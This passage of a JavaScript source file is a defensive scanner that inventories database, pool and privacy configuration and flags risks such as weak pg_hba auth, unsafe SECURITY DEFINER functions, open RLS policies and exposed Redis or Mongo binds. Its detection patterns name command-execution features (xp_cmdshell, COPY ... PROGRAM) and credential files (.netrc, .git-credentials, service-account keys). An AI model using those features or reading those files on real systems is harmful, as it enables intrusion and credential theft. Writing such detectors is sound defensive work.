/**
 * data-guard.cjs (sevia v2.4.1)
 * Repository: https://github.com/adnan-rabban/sevia | License: MIT
 * Standalone zero-dependency database data-plane, migration/pool, and
 * Privacy-by-Code attack-surface inventory and evidence-based findings validator.
 *
 * Usage:
 *   node data-guard.cjs inventory [targetDir] [--max-entries <N>] [--max-red-flags <N>] [--max-files <N>] [--compact] [--include-tests] [--fail-on-red-flags]
 *   node data-guard.cjs validate <findings.json> --root <dir> [--allow-unverified-locations] [--require-snippet]
 *   node data-guard.cjs self-test
 */

'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const IGNORE_DIRS = new Set([
  '.git',
  'node_modules',
  'coverage',
  '.terraform',
  '.terragrunt-cache',
  '.pulumi',
  'cdk.out',
  'Pods',
  'DerivedData',
  '__pycache__',
  '.venv',
  'venv',
  'vendor',
  '.dart_tool',
  '.gradle',
]);
const BUILD_OUTPUT_DIRS = new Set(['dist', 'build', 'out', 'target', 'bin', 'obj']);
const PROJECT_MANIFEST_NAMES = new Set([
  'package.json',
  'Cargo.toml',
  'pom.xml',
  'build.gradle',
  'build.gradle.kts',
  'settings.gradle',
  'settings.gradle.kts',
  'pyproject.toml',
  'setup.py',
  'go.mod',
  'composer.json',
  'CMakeLists.txt',
  'Makefile',
  'pubspec.yaml',
  'tsconfig.json',
  'build.sbt',
  'schema.prisma',
  'alembic.ini',
  'flyway.conf',
  'flyway.toml',
  'liquibase.properties',
  'liquibase.yml',
  'liquibase.yaml',
  'prisma.config.ts',
  'prisma.config.js',
  'prisma.config.mjs',
  'prisma.config.cjs',
  'ormconfig.json',
  'ormconfig.js',
  'ormconfig.ts',
  '.sequelizerc',
  'hibernate.cfg.xml',
  'airflow.cfg',
  'rabbitmq.conf',
  'pg_hba.conf',
  'postgresql.conf',
  'postgres.conf',
  'pg_service.conf',
  'proxysql.cnf',
  'redis.conf',
  'valkey.conf',
  'mongod.conf',
  'my.cnf',
  'mariadb.cnf',
]);
function isProjectManifestEntry(entry) {
  if (PROJECT_MANIFEST_NAMES.has(entry.name)) return true;
  if (entry.isFile() && /\.(?:csproj|fsproj|vbproj|sln|wixproj)$/i.test(entry.name)) return true;
  if (entry.isDirectory() && /\.(?:xcodeproj|xcworkspace)$/i.test(entry.name)) return true;
  return false;
}

const INSTALLED_SKILLS_DIR_RE = /(?:^|\/)\.[^/]+\/skills(?:\/|$)/i;
const MAX_FILE_BYTES = 2 * 1024 * 1024;
const MAX_LINE_LENGTH = 4096;
const DEFAULT_MAX_FILES = 15000;

// Deliberately excludes .rb/.erb so Ruby remains reported in coverage.unscanned_languages
const CODE_EXTS = new Set([
  '.sql',
  '.prisma',
  '.conf',
  '.cnf',
  '.ini',
  '.acl',
  '.properties',
  '.xml',
  '.sh',
  '.yml',
  '.yaml',
  '.json',
  '.toml',
  '.ts',
  '.tsx',
  '.js',
  '.jsx',
  '.mjs',
  '.cjs',
  '.mts',
  '.cts',
  '.py',
  '.go',
  '.php',
  '.java',
  '.cs',
  '.rs',
]);
const BACKTICK_MULTILINE_EXTS = new Set(['.ts', '.tsx', '.js', '.jsx', '.mjs', '.cjs', '.mts', '.cts', '.go']);
const C_STYLE_COMMENT_EXTS = new Set([
  '.ts',
  '.tsx',
  '.js',
  '.jsx',
  '.mjs',
  '.cjs',
  '.mts',
  '.cts',
  '.rs',
  '.cs',
  '.java',
  '.go',
  '.php',
  '.prisma',
]);
const HASH_COMMENT_EXTS = new Set(['.conf', '.cnf', '.ini', '.acl', '.properties', '.sh', '.bash', '.ps1', '.yml', '.yaml', '.toml', '.py']);
const YAML_EXTS = new Set(['.yml', '.yaml']);
const APP_CODE_EXTS = new Set(['.ts', '.tsx', '.js', '.jsx', '.mjs', '.cjs', '.mts', '.cts', '.py', '.go', '.php', '.java', '.cs', '.rs']);

const PG_HBA_FILE_RE = /^pg_hba[^/]*\.conf$/i;
const PG_CONF_FILE_RE = /^postgres(?:ql)?[^/]*\.conf$/i;
const PG_SERVICE_CONF_RE = /^pg_service[^/]*\.conf$/i;
const PGBOUNCER_CONF_RE = /^pgbouncer[^/]*\.ini$/i;
const MYSQL_CONF_RE = /^(?:my|mysql|mysqld|mariadb|proxysql)[^/]*\.(?:cnf|ini|conf)$/i;
const REDIS_CONF_RE = /^(?:redis|valkey)[^/]*\.conf$/i;
const RABBITMQ_CONF_RE = /^(?:rabbitmq[^/]*\.(?:conf|config)|advanced\.config)$/i;
const CLICKHOUSE_USERS_RE = /^users[^/]*\.xml$/i;
const MONGO_CONF_RE = /^mongod[^/]*\.(?:conf|ya?ml)$/i;
const SEARCH_CONF_RE = /^(?:elasticsearch|opensearch)[^/]*\.ya?ml$/i;
const DRIZZLE_CONF_RE = /^drizzle\.config\.(?:ts|js|mjs|cjs|mts|cts)$/i;
const PRISMA_CONF_RE = /^prisma\.config\.(?:ts|js|mjs|cjs|mts|cts)$/i;
const ORM_CONFIG_FILE_RE = /^(?:ormconfig\.(?:json|js|ts|mjs|cjs)|\.sequelizerc|hibernate\.cfg\.xml|flyway\.toml|liquibase\.ya?ml|db\.changelog[^/]*\.ya?ml|airflow\.cfg)$/i;
const ENV_FILE_RE = /^\.env(?:\.[a-z0-9._-]+)?$/i;
const ENV_TEMPLATE_RE = /^\.env(?:\.[a-z0-9._-]+)?\.(?:example|sample|template|dist)$/i;
const MIGRATION_DIR_RE = /(?:^|\/)(?:migrations?|prisma\/migrations|db\/migrate|flyway|liquibase)(?:\/|$)/i;

const TEST_DIR_RE = /(?:^|\/)(?:tests?(?:[_-][a-z0-9_-]+)?|__tests__|__mocks__|fixtures?|e2e)(?:\/|$)/i;
const EXAMPLE_DIR_RE = /(?:^|\/)examples?(?:\/|$)/i;
const TEST_FILE_RE = /(?:\.(?:test|spec|e2e)\.[^.]+$|_test\.(?:go|rs|py|sql)$)/i;
const BINARY_CREDENTIAL_EXTS = new Set(['.p12', '.pfx', '.jks', '.keystore', '.kdbx']);
const SENSITIVE_CREDENTIAL_EXTS = new Set(['.pem', '.key']);
const SENSITIVE_CREDENTIAL_BASENAME_RE =
  /^(?:credentials|\.npmrc|\.pypirc|\.netrc|\.git-credentials|service[-_]?account(?:[._-][a-z0-9_-]+)?\.json|gcp[-_]?credentials(?:[._-][a-z0-9_-]+)?\.json|firebase[-_]?adminsdk(?:[._-][a-z0-9_-]+)?\.json)$/i;

function isBinaryCredentialFile(ext) {
  return BINARY_CREDENTIAL_EXTS.has(ext);
}

function isSensitiveCredentialFile(ext, base) {
  if (SENSITIVE_CREDENTIAL_EXTS.has(ext)) return true;
  if (SENSITIVE_CREDENTIAL_BASENAME_RE.test(base)) return true;
  if (ENV_FILE_RE.test(base) && !ENV_TEMPLATE_RE.test(base)) return true;
  return false;
}

const RED_FLAGS_NOTE =
  'Heuristic single-line and bounded-block database/privacy pattern leads only (test/fixture files skipped unless --include-tests is set). Verify surrounding schema/runtime context and falsify in Pass 2 before reporting as EXPLOITABLE; not a replacement for live DB posture checks (pg_hba, RLS runtime tests, KMS/backup drills).';

const ENTRY_POINT_PATTERNS = [
  {
    type: 'sql_schema_auth_rls',
    regex:
      /\b(?:CREATE\s+POLICY|ROW\s+LEVEL\s+SECURITY|SECURITY\s+DEFINER|SECURITY\s+INVOKER|security_invoker|CREATE\s+ROLE|ALTER\s+ROLE|RESET\s+ROLE|default_transaction_read_only|scram-sha-256|local[_-]infile|secure[_-]file[_-]priv|xp_cmdshell|COPY\b[^\n;]*\bPROGRAM)\b|^\s*(?:hostssl|hostnossl|host|local)\s+\S+\s+\S+/i,
  },
  {
    type: 'nosql_cache_search_config',
    regex:
      /\b(?:protected-mode|requirepass|rename-command|tls-replication|tls-cluster|javascriptEnabled|bindIp|bindIpAll|xpack\.security|plugins\.security|allow\.everyone\.if\.no\.acl\.found|KAFKA_(?:CFG_)?ALLOW_EVERYONE_IF_NO_ACL_FOUND|KAFKA_(?:CFG_)?(?:ADVERTISED_)?LISTENERS|EVALSHA|QdrantClient|Pinecone|pgvector)\b|^\s*(?:user\s+default|authorization\s*:)|\$\b(?:where|function)\b/,
  },
  {
    type: 'db_tls_crypto_backup',
    regex:
      /\b(?:sslmode|ssl-mode|channel_binding|server_tls_sslmode|tlsAllowInvalidCertificates|tlsInsecure|pgp_sym_(?:encrypt|decrypt)|autoEncryption|keyVaultNamespace|pgaudit|auditLog|pg_dump|mysqldump|archive_command|pg_terminate_backend)\b/i,
  },
  {
    type: 'migration_orm_pool',
    regex:
      /\b(?:set_config|lock_timeout|statement_timeout|idle_in_transaction_session_timeout|CONCURRENTLY|\$queryRawUnsafe|sql\.raw|pool_mode|datasource\s+db)\b/,
  },
  {
    type: 'privacy_pii_lifecycle',
    regex:
      /\b(?:consent_ledger|retention_expires_at|expireAfterSeconds|DataDeletionRequested|subject_encryption_keys|erasure_receipts|legal_hold|crypto[_-]shred|dsar|right_to_erasure|handleErasureRequest|eraseAccount\w*|erase_user|deleteUserData|purgePii|forgetUser|deleted_at)\b/i,
  },
];

function isEnvFile(base) {
  return ENV_FILE_RE.test(base);
}

function isEnvTemplate(base) {
  return ENV_TEMPLATE_RE.test(base);
}

function isInsideYamlParentKey(codeLines, idx, parentRe, maxBack = 30) {
  const curIndent = codeLines[idx].search(/\S/);
  if (curIndent < 0) return false;
  for (let i = idx - 1; i >= Math.max(0, idx - maxBack); i--) {
    const line = codeLines[i];
    if (!line.trim()) continue;
    const indent = line.search(/\S/);
    if (indent < curIndent) {
      return parentRe.test(line);
    }
  }
  return false;
}

function isInsideNestedYamlParents(codeLines, idx, parentRe, grandParentRe, maxBack = 30) {
  const curIndent = codeLines[idx].search(/\S/);
  if (curIndent < 0) return false;
  let parentIdx = -1;
  let parentIndent = -1;
  for (let i = idx - 1; i >= Math.max(0, idx - maxBack); i--) {
    const line = codeLines[i];
    if (!line.trim()) continue;
    const indent = line.search(/\S/);
    if (indent < curIndent) {
      if (!parentRe.test(line)) return false;
      parentIdx = i;
      parentIndent = indent;
      break;
    }
  }
  if (parentIdx < 0) return false;
  for (let i = parentIdx - 1; i >= Math.max(0, parentIdx - maxBack); i--) {
    const line = codeLines[i];
    if (!line.trim()) continue;
    const indent = line.search(/\S/);
    if (indent < parentIndent) {
      return grandParentRe.test(line);
    }
  }
  return false;
}

function getPgHbaAuthMethod(line) {
  const tokens = [];
  let i = 0;
  while (i < line.length && tokens.length < 7) {
    while (i < line.length && /\s/.test(line[i])) i++;
    if (i >= line.length) break;
    if (line[i] === '"') {
      let j = i + 1;
      while (j < line.length) {
        if (line[j] === '"' && line[j + 1] === '"') {
          j += 2;
          continue;
        }
        if (line[j] === '"') {
          j++;
          break;
        }
        j++;
      }
      tokens.push(line.slice(i, j));
      i = j;
    } else {
      let j = i;
      while (j < line.length && !/\s/.test(line[j])) j++;
      tokens.push(line.slice(i, j));
      i = j;
    }
  }
  if (tokens.length < 4) return null;
  const connType = tokens[0].toLowerCase();
  if (connType === 'local') return tokens[3];
  if (/^host(?:ssl|nossl|gssenc|nogssenc)?$/.test(connType)) {
    if (tokens.length < 5) return null;
    const tok4 = tokens[4];
    const isNetmask = /^\d{1,3}(?:\.\d{1,3}){3}$/.test(tok4) || (/^[0-9a-f:]+$/i.test(tok4) && tok4.includes(':'));
    return isNetmask ? tokens[5] || null : tok4;
  }
  return null;
}

function isPgHbaWeakAuthMethod(codeLines, idx) {
  const method = getPgHbaAuthMethod(codeLines[idx]);
  return Boolean(method && /^(?:trust|password|md5)$/i.test(method));
}

function isPgHbaHostNoSslAllowed(codeLines, idx) {
  const method = getPgHbaAuthMethod(codeLines[idx]);
  if (method && /^reject$/i.test(method)) return false;
  return true;
}

function isSecurityDefinerMissingSearchPath(codeLines, idx, match, fileCtx) {
  const curLine = codeLines[idx];
  const hasSemiOnLine = curLine.includes(';');
  if (!hasSemiOnLine && fileCtx) {
    if (fileCtx.secDefinerCache.has(idx)) return fileCtx.secDefinerCache.get(idx);
  }
  let block;
  if (hasSemiOnLine) {
    const prevSemi = curLine.lastIndexOf(';', match.index);
    const nextSemi = curLine.indexOf(';', match.index + match[0].length);
    const sliceStart = prevSemi >= 0 ? prevSemi + 1 : 0;
    if (nextSemi >= 0) {
      block = curLine.slice(sliceStart, nextSemi + 1);
    } else {
      const parts = [curLine.slice(sliceStart)];
      const maxEnd = Math.min(codeLines.length - 1, idx + 60);
      for (let i = idx + 1; i <= maxEnd; i++) {
        const t = codeLines[i].trim();
        if (/^(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(t)) break;
        parts.push(codeLines[i]);
      }
      block = parts.join('\n');
    }
  } else {
    let start = Math.max(0, idx - 8);
    for (let i = idx - 1; i >= start; i--) {
      const t = codeLines[i].trim();
      if (/^(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(t)) {
        start = i;
        break;
      }
    }
    let end = Math.min(codeLines.length - 1, idx + 60);
    for (let i = idx + 1; i <= end; i++) {
      const t = codeLines[i].trim();
      if (/^(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(t)) {
        end = i - 1;
        break;
      }
    }
    block = codeLines.slice(start, end + 1).join('\n');
  }
  const evaluate = () => {
    // Exclude MySQL/MariaDB SQL SECURITY DEFINER views/routines (no PostgreSQL search_path concept),
    // without excluding PostgreSQL `LANGUAGE sql SECURITY DEFINER` functions
    if (/(?<!\bLANGUAGE\s+)\bSQL\s+SECURITY\s+DEFINER\b/i.test(block) || /\bDEFINER\s*=/i.test(block)) {
      return false;
    }
    const spMatch = /\bSET\s+search_path\s*(?:=|\bTO\b|\bFROM\s+CURRENT\b)\s*([^\n;]*)/i.exec(block);
    if (!spMatch) return true;
    if (/\bSET\s+search_path\s+FROM\s+CURRENT\b/i.test(spMatch[0])) return true;
    const spValue = spMatch[1].replace(/\b(?:AS|BEGIN|LANGUAGE|IMMUTABLE|STABLE|VOLATILE|STRICT|COST|ROWS)\b[\s\S]*$/i, '').trim();
    if (/^DEFAULT\b/i.test(spValue)) return true;
    if (/(?:^|[\s,'"])public(?:[\s,'",]|$)/i.test(spValue)) return true;
    // Flag pg_temp appearing first (or as sole schema) in search_path (object shadowing)
    const schemas = spValue
      .split(',')
      .map((s) => s.trim().replace(/^['"]|['"]$/g, '').toLowerCase())
      .filter((s) => s.length > 0);
    if (schemas.length > 0 && schemas[0] === 'pg_temp') return true;
    return false;
  };
  const result = evaluate();
  if (!hasSemiOnLine && fileCtx) fileCtx.secDefinerCache.set(idx, result);
  return result;
}

function isTautologicalWriteRlsPolicy(codeLines, idx, match, fileCtx) {
  const curLine = codeLines[idx];
  const hasSemiOnLine = curLine.includes(';');
  if (!hasSemiOnLine && fileCtx) {
    if (fileCtx.rlsPolicyCache.has(idx)) return fileCtx.rlsPolicyCache.get(idx);
  }
  const parts = [];
  const firstTail = curLine.slice(match.index);
  const firstSemi = firstTail.indexOf(';');
  if (firstSemi >= 0) {
    parts.push(firstTail.slice(0, firstSemi + 1));
  } else {
    parts.push(firstTail);
    for (let i = idx + 1; i < Math.min(codeLines.length, idx + 12); i++) {
      const line = codeLines[i];
      if (/^\s*(?:CREATE|ALTER|DROP|GRANT|REVOKE)\b/i.test(line)) break;
      const semi = line.indexOf(';');
      if (semi >= 0) {
        parts.push(line.slice(0, semi + 1));
        break;
      }
      parts.push(line);
    }
  }
  const stmt = parts.join('\n');
  // Read-only public catalog policies (FOR SELECT USING (true)) are legitimate and excluded
  const result = /\bFOR\s+SELECT\b/i.test(stmt)
    ? false
    : /\b(?:USING|WITH\s+CHECK)\s*\(\s*(?:\(?\s*true\s*\)?|1\s*=\s*1)\s*\)/i.test(stmt);
  if (!hasSemiOnLine && fileCtx) fileCtx.rlsPolicyCache.set(idx, result);
  return result;
}

function hasPrecedingSqlKeyword(codeLines, idx, matchIndex, keywordRe, maxBack = 6) {
  const beforeOnLine = codeLines[idx].slice(0, matchIndex);
  const prevSemi = beforeOnLine.lastIndexOf(';');
  const tail = prevSemi >= 0 ? beforeOnLine.slice(prevSemi + 1) : beforeOnLine;
  if (keywordRe.test(tail)) return true;
  if (prevSemi >= 0) return false;
  for (let i = idx - 1; i >= Math.max(0, idx - maxBack); i--) {
    const line = codeLines[i];
    const semi = line.lastIndexOf(';');
    const segment = semi >= 0 ? line.slice(semi + 1) : line;
    if (keywordRe.test(segment)) return true;
    if (semi >= 0) return false;
  }
  return false;
}

function splitCallArgsBounded(src, openParenIdx, maxChars = 1024) {
  const args = [];
  let cur = '';
  let depth = 0;
  let quote = null;
  let dollarTag = null;
  let escaped = false;
  const endLimit = Math.min(src.length, openParenIdx + maxChars);
  for (let i = openParenIdx; i < endLimit; i++) {
    const ch = src[i];
    if (dollarTag !== null) {
      if (ch === '$' && src.startsWith(dollarTag, i)) {
        cur += dollarTag;
        i += dollarTag.length - 1;
        dollarTag = null;
        continue;
      }
      cur += ch;
      continue;
    }
    if (quote !== null) {
      cur += ch;
      if (escaped) {
        escaped = false;
      } else if (ch === '\\' && quote !== "'") {
        escaped = true;
      } else if (quote === "'" && ch === "'" && src[i + 1] === "'") {
        cur += "'";
        i++;
      } else if (ch === quote) {
        quote = null;
      }
      continue;
    }
    if (ch === '$') {
      const tag = readSqlDollarTag(src, i);
      if (tag) {
        dollarTag = tag;
        cur += tag;
        i += tag.length - 1;
        continue;
      }
    }
    if (ch === "'" || ch === '"' || ch === '`') {
      quote = ch;
      if (depth >= 1) cur += ch;
      continue;
    }
    if (ch === '(') {
      depth++;
      if (depth > 1) cur += ch;
      continue;
    }
    if (ch === ')') {
      depth--;
      if (depth === 0) {
        args.push(cur.trim());
        return args;
      }
      cur += ch;
      continue;
    }
    if (ch === ',' && depth === 1) {
      args.push(cur.trim());
      cur = '';
      continue;
    }
    if (depth >= 1) cur += ch;
  }
  return null;
}

function isSessionLevelTenantSet(codeLines, idx, match) {
  const snippet = match[0];
  if (/^\s*set_config\b/i.test(snippet)) {
    const openIdx = match.index + snippet.indexOf('(');
    const args = splitCallArgsBounded(codeLines[idx], openIdx, 512);
    if (!args || args.length < 3) return false;
    const keyArg = args[0].replace(/^['"]|['"]$/g, '');
    const localArg = args[2].replace(/^['"]|['"]$/g, '').trim().toLowerCase();
    if (localArg !== 'false' && localArg !== 'f') return false;
    return /(?:tenant|org_id|account_id|workspace|user_id)/i.test(keyArg);
  }
  // Direct SQL: SET [SESSION] app.current_tenant = ... (excluding SET LOCAL / RESET)
  return true;
}

function isNonLocalDbTlsDisabled(codeLines, idx, match) {
  const line = codeLines[idx];
  if (
    /(?:localhost|127\.0\.0\.1|\[::1\]|::1\b|host\.docker\.internal|(?:^|[=;(])(?:\(localdb\)|\(local\))|\bData\s+Source\s*=\s*\.(?:[\\;,\s'"]|$))/i.test(
      line
    )
  ) {
    return false;
  }
  if (match) {
    const m = match[0];
    // Require SQL Server connection-string context for Encrypt=False and MySQL DSN context for tls=skip-verify
    if (/^\s*Encrypt\b/i.test(m) && !/\b(?:Server|Data\s+Source|Initial\s+Catalog|User\s+Id|sqlserver)\s*[:=]/i.test(line)) {
      return false;
    }
    if (/^tls=skip-verify$/i.test(m) && !/(?:@tcp\(|@unix\(|mysql|mariadb|parseTime=)/i.test(line)) {
      return false;
    }
    // Exclude defensive validation guards such as: if (url.includes('sslmode=disable')) throw new Error(...)
    const before = line.slice(Math.max(0, match.index - 64), match.index);
    if (
      /(?:\.(?:includes|indexOf|contains|startsWith|endsWith|match|search)|(?:stripos|strpos|str_contains|strings\.Contains))\s*\(\s*['"`][^'"`]*$/i.test(
        before
      ) &&
      /\b(?:if|elif|unless|assert|require|throw|raise|return\s+(?:false|err|Err|errors\.New|fmt\.Errorf)|reject)\b/i.test(
        line
      )
    ) {
      return false;
    }
  }
  return true;
}

function isHardcodedPgcryptoLiteral(codeLines, idx, match) {
  const openIdx = match.index + match[0].indexOf('(');
  const args = splitCallArgsBounded(codeLines[idx], openIdx, 512);
  if (!args || args.length < 2) return false;
  const keyArg = args[1].trim();
  let val = null;
  const singleMatch = /^'([^']{4,})'$/.exec(keyArg);
  if (singleMatch) {
    val = singleMatch[1].trim();
  } else {
    const dollarMatch = /^(\$(?:[A-Za-z_][A-Za-z0-9_]*)?\$)([\s\S]{4,})\1$/.exec(keyArg);
    if (dollarMatch) val = dollarMatch[2].trim();
  }
  if (!val) return false;
  if (/^(?:<[^>]+>|\$\{[^}]+\}|\$[0-9]+|REDACTED|\*{3,})$/i.test(val)) return false;
  return true;
}

function findEnclosingCallContext(codeLines, idx, matchIndex, targetRe, maxBack = 25) {
  let braceDepth = 0;
  let parenDepth = 0;
  let bracketDepth = 0;
  const startLine = Math.max(0, idx - maxBack);
  for (let l = idx; l >= startLine; l--) {
    const line = codeLines[l];
    const startCol = l === idx ? matchIndex - 1 : line.length - 1;
    for (let c = startCol; c >= 0; c--) {
      const ch = line[c];
      if (ch === '}') braceDepth++;
      else if (ch === '{') {
        if (braceDepth > 0) {
          braceDepth--;
        } else {
          const prefix = line.slice(0, c);
          if (targetRe.test(prefix)) return true;
          if (!prefix.trim() && l > startLine && targetRe.test(codeLines[l - 1])) return true;
          if (/=\s*$/.test(prefix) && !/\(\s*$/.test(prefix)) return false;
        }
      } else if (ch === ')') parenDepth++;
      else if (ch === '(') {
        if (parenDepth > 0) {
          parenDepth--;
        } else {
          const prefix = line.slice(0, c);
          if (targetRe.test(prefix)) return true;
          if (!prefix.trim() && l > startLine && targetRe.test(codeLines[l - 1])) return true;
          return false;
        }
      } else if (ch === ']') bracketDepth++;
      else if (ch === '[') {
        if (bracketDepth > 0) bracketDepth--;
      } else if (ch === ';' && braceDepth === 0 && parenDepth === 0 && bracketDepth === 0) {
        return false;
      }
    }
  }
  return false;
}

function isOrmQueryLoggingContext(codeLines, idx, match, fileCtx) {
  const m = match[0];
  if (/^create_(?:async_)?engine\b/i.test(m)) {
    const openIdx = match.index + m.indexOf('(');
    let depth = 0;
    const maxLook = Math.min(codeLines.length - 1, idx + 10);
    for (let l = idx; l <= maxLook; l++) {
      const ln = codeLines[l];
      const startCol = l === idx ? openIdx : 0;
      let segEnd = ln.length;
      for (let c = startCol; c < ln.length; c++) {
        if (ln[c] === '(') depth++;
        else if (ln[c] === ')') {
          depth--;
          if (depth === 0) {
            segEnd = c;
            break;
          }
        }
      }
      const seg = ln.slice(startCol, segEnd);
      if (/\becho\s*=\s*True\b/.test(seg)) return true;
      if (depth === 0) break;
    }
    return false;
  }
  if (/^\s*show-sql\s*:/i.test(m)) {
    return isInsideYamlParentKey(codeLines, idx, /^\s*jpa\s*:/i, 12);
  }
  if (/^logging\s*:/i.test(m)) {
    const linePrefix = codeLines[idx].slice(0, match.index);
    const simpleLine = !/[{}(]/.test(linePrefix);
    const cacheKey = simpleLine ? `logging:${idx}` : null;
    if (cacheKey && fileCtx && fileCtx.ormContextCache.has(cacheKey)) {
      return fileCtx.ormContextCache.get(cacheKey);
    }
    const ok = findEnclosingCallContext(
      codeLines,
      idx,
      match.index,
      /\b(?:DataSource|TypeOrmModule|createConnection|Sequelize)\b/i,
      25
    );
    if (cacheKey && fileCtx) fileCtx.ormContextCache.set(cacheKey, ok);
    return ok;
  }
  if (/^logger\s*:/i.test(m)) {
    const linePrefix = codeLines[idx].slice(0, match.index);
    const simpleLine = !/[{}(]/.test(linePrefix);
    const cacheKey = simpleLine ? `logger:${idx}` : null;
    if (cacheKey && fileCtx && fileCtx.ormContextCache.has(cacheKey)) {
      return fileCtx.ormContextCache.get(cacheKey);
    }
    const ok = findEnclosingCallContext(codeLines, idx, match.index, /\bdrizzle\b/i, 15);
    if (cacheKey && fileCtx) fileCtx.ormContextCache.set(cacheKey, ok);
    return ok;
  }
  if (/^log\s*:\s*\[/i.test(m)) {
    const linePrefix = codeLines[idx].slice(0, match.index);
    const simpleLine = !/[{}(]/.test(linePrefix);
    const cacheKey = simpleLine ? `prisma:${idx}` : null;
    let inPrisma;
    if (cacheKey && fileCtx && fileCtx.ormContextCache.has(cacheKey)) {
      inPrisma = fileCtx.ormContextCache.get(cacheKey);
    } else {
      inPrisma = findEnclosingCallContext(codeLines, idx, match.index, /\bPrismaClient\b/i, 15);
      if (cacheKey && fileCtx) fileCtx.ormContextCache.set(cacheKey, inPrisma);
    }
    if (!inPrisma) return false;
    const startCol = match.index + m.indexOf('[');
    const maxLook = Math.min(codeLines.length - 1, idx + 8);
    for (let l = idx; l <= maxLook; l++) {
      const ln = codeLines[l];
      const seg = l === idx ? ln.slice(startCol) : ln;
      const closeIdx = seg.indexOf(']');
      const slice = closeIdx >= 0 ? seg.slice(0, closeIdx) : seg;
      if (/['"]query['"]/.test(slice)) return true;
      if (closeIdx >= 0) break;
    }
    return false;
  }
  return true;
}

function isPgGrantToPublic(codeLines, idx, match, fileCtx) {
  const curLine = codeLines[idx];
  const semiOnLine = curLine.indexOf(';', match.index);
  const spanKey = `${idx}:${semiOnLine}`;
  if (fileCtx && fileCtx.pgGrantCheckedSpans.has(spanKey)) {
    return fileCtx.pgGrantCheckedSpans.get(spanKey);
  }
  const parts = [];
  if (semiOnLine >= 0) {
    parts.push(curLine.slice(match.index, semiOnLine));
  } else {
    parts.push(curLine.slice(match.index));
    const maxLook = Math.min(codeLines.length - 1, idx + 6);
    for (let i = idx + 1; i <= maxLook; i++) {
      const ln = codeLines[i];
      if (/^\s*(?:CREATE|ALTER|DROP|REVOKE|GRANT)\b/i.test(ln)) break;
      const semi = ln.indexOf(';');
      if (semi >= 0) {
        parts.push(ln.slice(0, semi));
        break;
      }
      parts.push(ln);
    }
  }
  const stmt = parts.join(' ');
  const evaluate = () => {
    if (!/\bON\b/i.test(stmt)) return false;
    const onIdx = stmt.search(/\bON\b/i);
    const afterOn = stmt.slice(onIdx + 2);
    const toMatch = /\bTO\s+([^\n;]+)$/i.exec(afterOn);
    if (!toMatch) return false;
    const granteeList = toMatch[1].replace(/\b(?:WITH\s+GRANT\s+OPTION|GRANTED\s+BY)\b[\s\S]*$/i, '');
    return granteeList
      .split(',')
      .map((role) => role.trim().replace(/^["']|["']$/g, ''))
      .some((role) => /^PUBLIC$/i.test(role));
  };
  const result = evaluate();
  if (fileCtx) fileCtx.pgGrantCheckedSpans.set(spanKey, result);
  return result;
}

function isRedisBindAllInterfaces(codeLines, idx, match) {
  const raw = (match[1] || '').trim();
  const tokens = raw.split(/\s+/);
  return tokens.some((tok) => {
    const cleaned = tok.replace(/^['"]|['"]$/g, '').replace(/^-/, '');
    return cleaned === '0.0.0.0' || cleaned === '::' || cleaned === '*' || cleaned === '::*';
  });
}

function isRedisAclUnauthAll(codeLines, idx, match) {
  const raw = (match[2] || '').trim();
  const tokens = raw.split(/\s+/);
  let enabled = false;
  let nopass = false;
  let allCommands = false;
  for (const tok of tokens) {
    const low = tok.toLowerCase();
    if (low === 'on') enabled = true;
    else if (low === 'off') enabled = false;
    else if (low === 'nopass') nopass = true;
    else if (low === 'resetpass' || tok.startsWith('>') || tok.startsWith('#')) nopass = false;
    else if (low === '+@all' || low === 'allcommands') allCommands = true;
    else if (low === '-@all' || low === 'nocommands') allCommands = false;
  }
  return enabled && nopass && allCommands;
}

function isMongoBindAllInterfaces(codeLines, idx, match) {
  const line = codeLines[idx];
  const inNet =
    /^\s*net\.(?:bindIp|bindIpAll)\s*:/i.test(line) ||
    /^\s*net\s*:\s*\{/i.test(line) ||
    isInsideYamlParentKey(codeLines, idx, /^\s*net\s*:/i, 30);
  if (!inNet) return false;
  if (/\bbindIpAll\s*:\s*['"]?true['"]?\b/i.test(match[0])) return true;
  const rawIps = (match[1] || '')
    .trim()
    .replace(/^\[\s*|\s*\]$/g, '')
    .replace(/^(['"])(.*)\1$/, '$2');
  return rawIps
    .split(',')
    .map((tok) => tok.trim().replace(/^['"]|['"]$/g, ''))
    .some((ip) => ip === '0.0.0.0' || ip === '::');
}

function isMongoSecuritySetting(codeLines, idx) {
  const line = codeLines[idx];
  if (/^\s*security\.(?:authorization|javascriptEnabled)\s*:/i.test(line)) return true;
  if (/^\s*security\s*:\s*\{/i.test(line)) return true;
  return isInsideYamlParentKey(codeLines, idx, /^\s*security\s*:/i, 30);
}

function isCeleryPickleConfig(codeLines, idx, match, fileCtx) {
  const line = codeLines[idx];
  const afterKey = line.slice(match.index + match[0].length);
  // Reject defensive comparisons like: if app.conf.task_serializer == 'pickle':
  if (/^\s*(?:==|!=)/.test(afterKey)) return false;
  const assignMatch = /^\s*[:=]/.exec(afterKey);
  if (!assignMatch) return false;
  const rhs = afterKey.slice(assignMatch[0].length);
  const ext = fileCtx ? fileCtx.ext : '';
  const isConfigLike = ext === '.yml' || ext === '.yaml' || ext === '.ini' || (fileCtx && fileCtx.isEnv);
  if (/['"]pickle['"]/i.test(rhs)) return true;
  if (isConfigLike && /(?:^|[\s,[\]-])pickle(?=$|[\s,\]#])/i.test(rhs)) return true;
  // Multi-line YAML/Python list (line ends with `[` or empty after `:`)
  if (/^\s*(?:\[|\s*)$/.test(rhs)) {
    const maxLook = Math.min(codeLines.length - 1, idx + 6);
    for (let l = idx + 1; l <= maxLook; l++) {
      const ln = codeLines[l];
      if (!ln.trim()) continue;
      if (/['"]pickle['"]/i.test(ln)) return true;
      if (isConfigLike && /^\s*-\s*['"]?pickle['"]?(?:\s|$)/i.test(ln)) return true;
      if (ln.includes(']')) break;
      if (isConfigLike && !/^\s*-/.test(ln) && ln.search(/\S/) <= line.search(/\S/)) break;
    }
  }
  return false;
}

function isClickhouseEmptyDefaultPassword(codeLines, idx, _match, fileCtx) {
  if (!fileCtx || !fileCtx.isClickhouseUsers) return false;
  // Check enclosing <default>...</default> block without sibling hashed password tag
  let openDefault = -1;
  for (let i = idx; i >= Math.max(0, idx - 25); i--) {
    if (/<\/default>/i.test(codeLines[i]) && i < idx) return false;
    if (/<default\b[^>]*>/i.test(codeLines[i])) {
